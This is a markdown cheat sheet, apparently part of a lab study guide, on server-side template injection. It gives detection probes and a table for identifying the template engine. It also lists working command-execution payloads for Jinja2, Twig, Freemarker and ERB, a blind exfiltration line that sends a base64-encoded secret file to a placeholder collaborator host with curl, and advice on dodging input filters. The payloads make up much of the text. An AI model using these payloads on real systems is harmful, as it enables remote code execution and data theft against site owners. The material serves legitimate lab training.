# Server-Side Template Injection (SSTI)

[← Back to index](../README.md) · Stage 3 (read the file)

When your input is rendered as part of a template, you can inject template syntax the engine evaluates — usually straight to RCE.

> **The one rule:** **Detect** → **identify the engine** → **escalate** to command execution → **read** the file. Don't fire an engine-specific payload until you know the engine.

## Decision tree

```mermaid
flowchart TD
  A["Inject a math probe"] --> B{"Does it evaluate?"}
  B -->|no| NOT["Not SSTI — maybe XSS"]
  B -->|yes| C{"Which syntax worked?"}
  C -->|dollar-brace| FM["Freemarker / Velocity"]
  C -->|double-brace| JT["Jinja2 / Twig"]
  C -->|erb tags| ERB["Ruby ERB"]
  FM --> RCE["Escalate to command exec"]
  JT --> RCE
  ERB --> RCE
  RCE --> OUT["cat /home/carlos/secret"]
```

## 1. Detect

```text
${7*7}   {{7*7}}   <%= 7*7 %>   #{7*7}   ${{7*7}}   *{7*7}
# 49 back = SSTI. Reflected literally = not SSTI (test XSS).
```

## 2. Identify the engine

| Engine | Evaluates | Tell |
|---|---|---|
| Jinja2 (Python) | `{{7*7}}` and `{{7*'7'}}`=7777777 | Flask apps |
| Twig (PHP) | `{{7*7}}` but `{{7*'7'}}`=49 | Symfony |
| Freemarker (Java) | `${7*7}` | `?new()` gadget |
| ERB (Ruby) | `<%= 7*7 %>` | Rails |

## 3. Escalate to command execution

```text
# Jinja2
{{cycler.__init__.__globals__.os.popen('cat /home/carlos/secret').read()}}
# Twig
{{['cat /home/carlos/secret']|filter('system')}}
# Freemarker
<#assign e="freemarker.template.utility.Execute"?new()>${e("cat /home/carlos/secret")}
# ERB
<%= `cat /home/carlos/secret` %>
```

> No RCE but you can read objects? Some labs only expose template context (a config with the secret). Walk the object graph — `{{config}}` (Jinja), `{{dump(_context)}}` (Twig) — before reaching for command exec.

## 4. Read the file (blind)

```bash
...popen('curl https://ID.COLLAB/?d=$(cat /home/carlos/secret|base64)')...
```

## Troubleshooting

- **Reflected literally** → not SSTI; check XSS.
- **Evaluates but RCE blocked** → sandbox; try the engine's sandbox-escape gadget or read context objects.
- **Wrong engine** → `{{7*'7'}}` distinguishes Jinja (7777777) from Twig (49).
- **No output** → blind; exfil via Collaborator or write to the webroot.
- **Input filtered** → other injection points; concatenate strings to dodge keyword filters.
